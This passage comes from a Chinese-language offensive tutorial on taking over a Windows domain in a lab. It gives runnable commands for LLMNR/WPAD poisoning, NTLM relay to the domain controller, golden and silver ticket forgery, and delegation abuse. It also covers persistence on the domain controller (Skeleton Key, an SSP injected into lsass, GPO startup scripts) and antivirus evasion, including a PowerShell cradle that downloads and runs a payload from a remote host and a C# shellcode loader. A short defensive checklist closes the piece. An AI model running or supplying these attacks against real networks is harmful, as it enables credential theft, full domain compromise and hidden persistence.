win7     172.16.127.184   普通域用户
win10    172.16.127.170   域管
dcserver 172.16.127.173   域控
kali     172.16.127.129   攻击机
```

工具：Responder、impacket。

**LLMNR。** LLMNR（链路本地多播名称解析）是 DNS 数据包格式的一种应用，让 IPv4/IPv6 主机在同一本地链路上解析名称；Vista / Server 2008 / Win7 / Win8 / Win10 都内置，Linux 也有 systemd-resolved 实现，定义在 RFC 4795。

它的用途是：DNS 服务器不可用时，客户端用 LLMNR 解析本地网段名称——路由器故障、所有 DNS 都断了，子网里的机器仍能对等解析。

翻译成白话：你在内网访正常访问 `jumbo01`，某天手抖输成了不存在的 `jumbo02`，客户端就会在内网大喊「谁是 jumbo02」。

攻击 v1.0：访问不存在的机器，结果是这样：

![访问不存在的机器](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_52.png)

如果这时候有人应答「我就是 jumbo02」，结果就变了。攻击机执行：

```
responder -I eth0
```

客户端再访问 jumbo02，就弹出要输密码：

![客户端提示输入密码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_53.png)

输入密码后，攻击机收到 net-ntlm：

![Responder 收到 net-ntlm](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_54.png)

拿到 net-ntlm 就可以上 hashcat 破解。

**WPAD。** WPAD（Web 代理自动发现协议）是客户端用 DHCP/DNS 定位代理配置文件 URL 的方法；拿到配置文件后执行它，决定某个 URL 走哪个代理。

白话版：你浏览器开着「自动检测设置」（默认配置），上网时客户端就会问「谁是 wpad 服务器」，拿到 pac 文件后照着走。

攻击 v1.0：本来想访问 `www.chinabaiker.com`，手滑打成 `www.chinabaikee.com`，默认要么跳搜索引擎、要么无法访问：

![访问错误域名](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_55.png)

伪造 wpad 服务器。攻击机执行（`-b` 强制 401 认证）：

```
responder -I eth0 -wFb
```

![Responder 伪造 WPAD](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_56.png)

客户端访问不存在的域名时，会跳出登录框：

![客户端弹出登录框](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_57.png)

输入账号密码后，攻击机收到明文：

![收到明文账号密码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_58.png)

从 Responder 的反馈能看出，本质是 wpad 欺骗返回了 401，骗到了凭据：

![Responder 反馈信息](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_59.png)

![Responder 反馈信息（续）](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_60.png)

攻击 v1.1：既然能让客户端下载我们的 pac，就能让它的流量走我们这边。用 msf 配 burp 演示代理抓流量：

```
use auxiliary/spoof/nbns/nbns_response
set regex WPAD
set spoofip attackip
run

use auxiliary/server/wpad
set proxy 172.16.127.155
run
```

实测只在「非域内但同网络」的机器的 Firefox 上成功：

![burp 抓到客户端流量](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_61.png)

为什么会出现这种限制？因为 **MS16-077** 补丁加了两道防护：

```
– WPAD 文件位置不再通过广播协议请求，只能通过 DNS
– 即使服务器要求，也不再自动发起认证
```

用 mitm6 让客户端把我们设成 IPv6 DNS 服务器，可以绕过一部分：

![mitm6 投毒](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_62.png)

wpad 在 Chrome 上欺骗成功：

![Chrome 上 wpad 欺骗成功](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_63.png)

注：以上成功案例仍然是在非域内机器上。

攻击 v2.0：说一千道一万，最关键的还是权限。SMB Relay 本身早在 MS08-068 就被修了，但在 SMB 签名未强制校验等情况下，NTLM-Relay 依然能用。

执行 Responder 时先关掉 SMB，把 445 让给 ntlmrelayx：

![Responder 关闭 SMB](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_64.png)

```
responder -I eth0
ntlmrelayx.py -t 172.16.127.173 -l ./
```

域管机器访问不存在的机器时，凭据被中继到域控，直接拿到 shell：

![ntlmrelayx 中继成功](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_65.png)

![拿到域控 shell](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_66.png)

**5.4 域信任（SID History 跨域提权）。** 存在子父域时默认是双向信任，可以利用 SID History 跨域提权：

![SID History 跨域提权流程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_67.png)

先用 mimikatz 拿子域的 krbtgt Hash：

```
lsadump::lsa /patch
```

![获取子域 krbtgt Hash](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_68.png)

再用 PowerView 拿父域 SID：

```
Get-DomainComputer -Domain jumbolab.com
```

![获取父域 SID](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_69.png)

然后伪造一张带 `sid=519`（企业管理员）的金票：

```
kerberos::golden /user:Administrator /krbtgt:5a1c26831592774a17f70370b8606449 /domain:child.jumbolab.com /sid:S-1-5-21-1786649982-4053697927-1628754434 /sids:S-1-5-21-4288736272-2299089681-4131927610-519 /ptt
```

成功拿下父域权限：

![获取父域权限](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_70.png)

**5.5 攻击 Kerberos。** 域里最核心的就是 Kerberos，配置不当甚至可以只用普通域用户提到 SYSTEM、拿到域控。

**PTT（票据传递）。**

金票据——TGT 由 krbtgt 加密，拿到 krbtgt hash 就能伪造任意权限的 TGT：

![金票据原理](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_71.png)

```
kerberos::purge
kerberos::golden /admin:administrator /domain:<域> /sid:<SID> /krbtgt:<krbtgt hash> /ticket:administrator.kirbi
kerberos::ptt administrator.kirbi
kerberos::tgt
dir \\dc.domain.com\c$
```

（这段在 mimikatz 里执行。）

银票据——伪造的是 TGS，用服务账号密码加密：

![银票据原理](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_72.png)

```
mimikatz.exe "kerberos::golden /domain:<域> /sid:<SID> /target:<域控全称> /service:cifs /rc4:<计算机账号 NTLM Hash> /user:<user> /ptt"
dir \\server\c$
```

![访问目标共享](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_73.png)

kekeo 也能做 PTT：

```
kekeo "tgt::ask /user:test1 /domain:test.local /ntlm:7ECFFFF0C3548187607A14BAD0F88BB1"
```

执行后生成票据 `TGT_test1@TEST.LOCAL_krbtgt~test.local@TEST.LOCAL.kirbi`，导入：

```
kekeo "kerberos::ptt TGT_test1@TEST.LOCAL_krbtgt~test.local@TEST.LOCAL.kirbi"
dir \\server\c$
```

**委派。**

**基于资源的约束委派（RBCD）。** 流程如下：

![RBCD 流程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_74.png)

简单理解：A 机器设置「基于资源的约束委派」给 B（设置 `msDS-AllowedToActOnBehalfOfOtherIdentity` 属性），B 就能通过 S4U 协议申请高权限票据去访问 A。

普通域用户默认可以添加 10 个机器账号。先添加 `spnspnspn$` 并设置该属性：

![添加机器账号并配置属性](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_75.png)

```
get-adcomputer win7 -properties principalsallowedtodelegatetoaccount
```

![查看委派配置](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_76.png)

用 S4U 申请高权限票据：

```
getST.py -dc-ip 172.16.127.173 jumbolab.com/spnspnspn$:spnspnspn -spn cifs/win7.jumbolab.com -impersonate administrator
```

导入票据并访问：

```
export KRB5CCNAME=administrator.ccache
smbexec.py -no-pass -k -debug win7.jumbolab.com
```

![RBCD 拿下目标](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_77.png)

**非约束委派。** 流程如下：

![非约束委派流程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_78.png)

简单理解：user 访问 service1 时，如果 service1 开启了非约束委派，user 会把自己的 TGT 交给 service1；于是 service1 可以拿这个 TGT 去访问 user 能访问的任何服务。

win7 机器开启了非约束委派：

![win7 开启非约束委派](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_79.png)

接着用 Spooler 打印机服务错误，强制让运行 spooler 的机器通过 Kerberos 或 NTLM 连接指定目标：

![Spooler 强制认证](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_80.png)

```
SpoolSample.exe dcserver win7
```

导出 TGT：

```
privilege::debug
sekurlsa::tickets /export
```

![导出 TGT](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_81.png)

导入票据：

```
kerberos::ptt [0;1f9fc7]-2-0-60a10000-DCSERVER$@krbtgt-JUMBOLAB.COM.kirbi
```

![导入 TGT 成功](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_82.png)

win7 上即可获取所有用户 hash：

![获取所有用户 hash](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_83.png)

怎么找配置了非约束委派的对象：

```
Get-NetUser -Unconstrained -Domain jumbolab.com       # 用户
Get-NetComputer -Unconstrained -Domain jumbolab.com   # 主机
```

**约束委派。** 流程如下：

![约束委派流程](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_84.png)

存在服务用户 test 并设置了约束委派：

![test 用户配置约束委派](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_85.png)

给服务账号注册 SPN：

```
setspn.exe -U -A test/test test
```

申请 TGT：

```
kekeo "tgt::ask /user:test /domain:jumbolab.com /password:aA123456"
```

![申请 TGT](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_86.png)

用 TGT 申请 ST：

```
kekeo "tgs::s4u /tgt:TGT_test@JUMBOLAB.COM_krbtgt~jumbolab.com@JUMBOLAB.COM.kirbi /user:Administrator@jumbolab.com /service:cifs/dcserver.jumbolab.com"
```

![S4U 申请 ST](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_87.png)

导入 ST：

```
kerberos::ptt TGS_Administrator@jumbolab.com@JUMBOLAB.COM_cifs~dcserver.jumbolab.com@JUMBOLAB.COM.kirbi
```

![导入 ST 成功](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_88.png)

查找配置了约束委派的对象：

```
Get-DomainUser -TrustedToAuth -Domain jumbolab.com       # 用户
Get-DomainComputer -TrustedToAuth -Domain jumbolab.com   # 主机
```

## 六、域维权：拿下域控之后

拿到域控只是开始，还要在上面做手脚做权限维持——最好做到「就算域控密码改了，我们依然连得上」。

**1. DSRM。** 相当于重置域控上的本地管理员密码。DSRM（目录服务还原模式）是域控的安全模式启动选项，允许管理员修复或重建 AD 数据库。DSRM 账户其实就对应域控上的本地 Administrator（非域管理员），装域控时会要求设置 DSRM 密码：

![安装时设置 DSRM 密码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_89.png)

在域控上同步 DSRM 密码：

```
ntdsutil
set DSRM password
SYNC FROM DOMAIN ACCOUNT username
Q
Q
```

![ntdsutil 同步 DSRM](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_90.png)

这样 DSRM 就变成了和 win7user 一样的密码：

![DSRM 密码同步结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_91.png)

**2. GPO。** 有管理员权限时，可以加组策略实现开机自启。域控上打开 `gpmc.msc`，编辑默认组策略：

![打开组策略管理](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_92.png)

添加启动项：

![添加启动脚本](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_93.png)

把文件放到对应的组策略目录下：

![放置文件到组策略目录](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_94.png)

强制刷新：

```
gpupdate /force
```

域内其他机器重启后会执行这个文件/脚本：

![重启后执行](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_95.png)

![执行结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_96.png)

**3. SSP。** SSP（Security Support Provider）可以理解为实现身份认证的 dll，SSPI 则是调用 SSP 的 API。系统启动时 SSP 会被加载进 `lsass.exe`——也就是说，自定义一个 dll 就能在启动时注入 lsass。

用 mimikatz：

```
1、把 mimilib.dll 复制到域控的 c:\windows\system32
2、在 HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Lsa\SecurityPackages 里添加 mimilib.dll
3、重启后即可记录登录密码
```

![记录到的登录密码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_97.png)

也可以不重启，通过 RPC 加载 SSP。

**4. Skeleton Key。** 用 mimikatz 装一个万能密码 `mimikatz`：

```
privilege::debug
misc::skeleton
```

执行后，用 `mimikatz` 当密码就能连域控——即使域控密码被改掉，我们依然控制得住：

![Skeleton Key 生效](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_98.png)

**5. HookPasswordChangeNotify。** 往 lsass.exe 注入 dll，Hook 住 `PasswordChangeNotify` 拦截改密动作——用来拦域内修改的密码。

![Hook 密码修改](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_99.png)

## 七、免杀处理：绕过 EDR 的最后一道门

上面这些工具和手法，现在的 EDR 基本都有防护。怎么绕过 AV，是另一场持久战。

**1. PowerShell 免杀。** 以 CS 上线生成的 powershell 命令为例，默认命令直接被拦：

![默认命令被拦截](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_100.png)

先试加无意义的特殊符号（比如 `^`）——不行：

![加 ^ 符号仍被拦](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_101.png)

把命令复制出来换个文件名——还是不行：

![换文件名仍被拦](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_102.png)

但改成 `.txt` 就过了：

```
jp.txt -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://1.2.3.4:80/a'))"
```

**2. 抓密码工具免杀。** 域控在线、工具被杀，想抓密码有三条路。

第一条，配合上面的 powershell 绕过，直接跑 ps1 版 mimikatz：

![ps1 版 mimikatz](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_103.png)

第二条，用 RPC 加载 SSP，让 lsass.exe 自己 dump 内存：

![lsass 自行 dump](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_104.png)

微软签名的 procdump 也能用：

![procdump 抓取](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_105.png)

第三条，对工具本身做免杀——找个看起来无害的实现：

![无害化的 wdigest 抓取代码](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_106.png)

手上没有编译环境或源码怎么办？拿一个已经被杀的工具：

![被查杀的工具](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_107.png)

用 Restorator 加个版本信息，就免杀了：

![用 Restorator 修改版本信息](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_108.png)

![免杀成功](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_109.png)

**3. 源码免杀。** 找个内存加载的源码，把 shellcode 加载执行。原理就三步：申请内存 → 写入 shellcode → 创建线程执行。

先用 CS 生成 shellcode：

![CS 生成 shellcode](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_110.png)

示例代码：

```
using System;
using System.Runtime.InteropServices;

namespace TCPMeterpreterProcess
{
    class Program
    {
        static void Main(string[] args)
        {
            // native function's compiled code
            // generated with metasploit
            byte[] shellcode = new byte[835] {
                0x… };

            UInt32 funcAddr = VirtualAlloc(0, (UInt32)shellcode.Length,
                MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            Marshal.Copy(shellcode, 0, (IntPtr)(funcAddr), shellcode.Length);
            IntPtr hThread = IntPtr.Zero;
            UInt32 threadId = 0;
            IntPtr pinfo = IntPtr.Zero;

            hThread = CreateThread(0, 0, funcAddr, pinfo, 0, ref threadId);
            WaitForSingleObject(hThread, 0xFFFFFFFF);
        }

        private static UInt32 MEM_COMMIT = 0x1000;
        private static UInt32 PAGE_EXECUTE_READWRITE = 0x40;

        [DllImport("kernel32")]
        private static extern UInt32 VirtualAlloc(UInt32 lpStartAddr,
            UInt32 size, UInt32 flAllocationType, UInt32 flProtect);

        [DllImport("kernel32")]
        private static extern bool VirtualFree(IntPtr lpAddress,
            UInt32 dwSize, UInt32 dwFreeType);

        [DllImport("kernel32")]
        private static extern IntPtr CreateThread(
            UInt32 lpThreadAttributes,
            UInt32 dwStackSize,
            UInt32 lpStartAddress,
            IntPtr param,
            UInt32 dwCreationFlags,
            ref UInt32 lpThreadId
        );

        [DllImport("kernel32")]
        private static extern bool CloseHandle(IntPtr handle);

        [DllImport("kernel32")]
        private static extern UInt32 WaitForSingleObject(
            IntPtr hHandle,
            UInt32 dwMilliseconds
        );

        [DllImport("kernel32")]
        private static extern IntPtr GetModuleHandle(
            string moduleName
        );

        [DllImport("kernel32")]
        private static extern UInt32 GetProcAddress(
            IntPtr hModule,
            string procName
        );

        [DllImport("kernel32")]
        private static extern UInt32 LoadLibrary(
            string lpFileName
        );

        [DllImport("kernel32")]
        private static extern UInt32 GetLastError();
    }
}
```

编译后成功绕过杀软：

![编译后免杀](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_111.png)

**4. 白名单免杀。** 用 Windows 自带的、信任度高的程序去执行我们的代码，比如 msbuild：

![msbuild 执行](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_112.png)

![msbuild 执行结果](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_113.png)

常用的执行 shellcode 白名单汇总：

```
github.com/Jumbo-WJB/windows_exec_ways
```

![白名单执行方式汇总](16_Windows_内网渗透全链路：从信息收集到拿下域控的七个环节_img_114.png)

## 写在最后

七个环节其实是递进的：**信息收集决定你打谁**，传输通道决定你能打到多深，提权和抓密码决定你手里有没有「钥匙」，横向移动和 Kerberos 攻击决定你能不能到域控，域维权决定你留不留得住，免杀决定这些动作会不会被发现。少一环，链条就断。

回头看这套打法能成立，靠的几乎都是「信任的滥用」——信任 hash 等于密码、信任票据自证、信任 LLMNR 会有人应答、信任 SID History、信任组策略会被执行。所以防守的方向也很清楚：

• **凭据层**：管理员密码改用 LAPS 托管、禁止域管登录普通机器、定期轮换 krbtgt（连改两次可让现有金票全部失效）

• **协议层**：强制 SMB 签名、关闭 LLMNR/WPAD、升级 MS14-068 / MS16-077 等补丁

• **权限层**：收紧机器账号的创建配额、审计非约束委派对象、定期跑 BloodHound 看自己的最短攻击路径

• **检测层**：盯 4624/4672 异常登录、krbtgt 的 DCSync 行为、WMI 永久订阅、Spooler 强制认证、lsass 异常访问

不可能面面俱到，比如 ACL 配置不当造成的提权、mimikatz 等工具的源码细节，都还值得慢慢啃。文中技术信息只限技术交流，切勿用于非法用途。行文仓促，不足之处欢迎批评指正。
